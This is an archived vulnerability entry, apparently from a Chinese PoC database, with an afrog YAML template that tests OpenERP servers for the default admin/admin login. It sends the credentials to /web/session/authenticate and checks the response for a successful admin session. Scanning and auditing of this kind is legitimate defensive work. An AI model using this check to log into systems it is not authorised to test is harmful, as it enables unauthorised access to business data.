---
title: 'openerp-default-password: Openerp Default Password'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Openerp
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/openerp-default-password.yaml
biupoc_url: https://poc.biu.life/ti/Br1tHO4mmK5Xu_AydRmZ1r9AL1CNcJLBK_-GX-2bYTzeyjwvTWIGeH4t1upHme1FC4Ij6-mqySw6xo5D
references:
- https://targetintegration.com/en_gb/how-to-find-the-lost-master-password-for-odooopenerp/
- https://www.vionblog.com/openerp-server-conf-for-openerp-7-explained/
- https://help.univention.com/t/odoo-master-password-to-create-db/13063
- https://www.odoo.com/forum/help-1/why-does-openerp-store-passwords-in-plain-text-by-default-6579
- https://github.com/SleepingBag945/dddd/releases
- https://www.ddosi.org/afrog/
- https://docs.bitnami.com/aws/apps/odoo/get-started/find-admin-password/
- https://www.odoo.com/forum/help-1/what-is-the-default-odoo-8-login-email-and-password-63903
- https://www.hillstonenet.com/subscription-security-services/ips-update-service/3_0_153.html
---

# openerp-default-password: Openerp Default Password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Br1tHO4mmK5Xu_AydRmZ1r9AL1CNcJLBK_-GX-2bYTzeyjwvTWIGeH4t1upHme1FC4Ij6-mqySw6xo5D) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Openerp
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

app="OpenERP"

## PoC

```yaml
id: openerp-default-password

info:
  name: Openerp Default Password
  author: zan8in
  severity: high
  verified: true
  description: |-
    app="OpenERP"
  tags: default-login,openerp
  created: 2023/06/24

set:
  hosturl: request.url
  r1: md5(randomLowercase(6))
rules:
  r0:
    request:
      method: POST
      path: /web/session/authenticate
      headers:
        Accept: application/json, text/javascript, */*; q=0.01
        Content-Type: application/json
        X-Requested-With: XMLHttpRequest
        Accept-Encoding: gzip, deflate
        Referer: "{{hosturl}}"
        Origin: "{{hosturl}}"
      body: |
        {"jsonrpc":"2.0","method":"call","params":{"db":"OPENERP7","login":"admin","password":"admin","base_location":"{{hosturl}}","session_id":"{{r1}}","context":{}},"id":"r7"}
    expression: |
      response.status == 200 && response.body.bcontains(b"\"username\": \"admin\",")
expression: r0()
```

独立文件：[`pocs/2025/2025_openerp-default-password-openerp-default-password.yaml`](../../pocs/2025/2025_openerp-default-password-openerp-default-password.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/openerp-default-password.yaml
- https://targetintegration.com/en_gb/how-to-find-the-lost-master-password-for-odooopenerp/
- https://www.vionblog.com/openerp-server-conf-for-openerp-7-explained/
- https://help.univention.com/t/odoo-master-password-to-create-db/13063
- https://www.odoo.com/forum/help-1/why-does-openerp-store-passwords-in-plain-text-by-default-6579
- https://github.com/SleepingBag945/dddd/releases
- https://www.ddosi.org/afrog/
- https://docs.bitnami.com/aws/apps/odoo/get-started/find-admin-password/
- https://www.odoo.com/forum/help-1/what-is-the-default-odoo-8-login-email-and-password-63903
- https://www.hillstonenet.com/subscription-security-services/ips-update-service/3_0_153.html
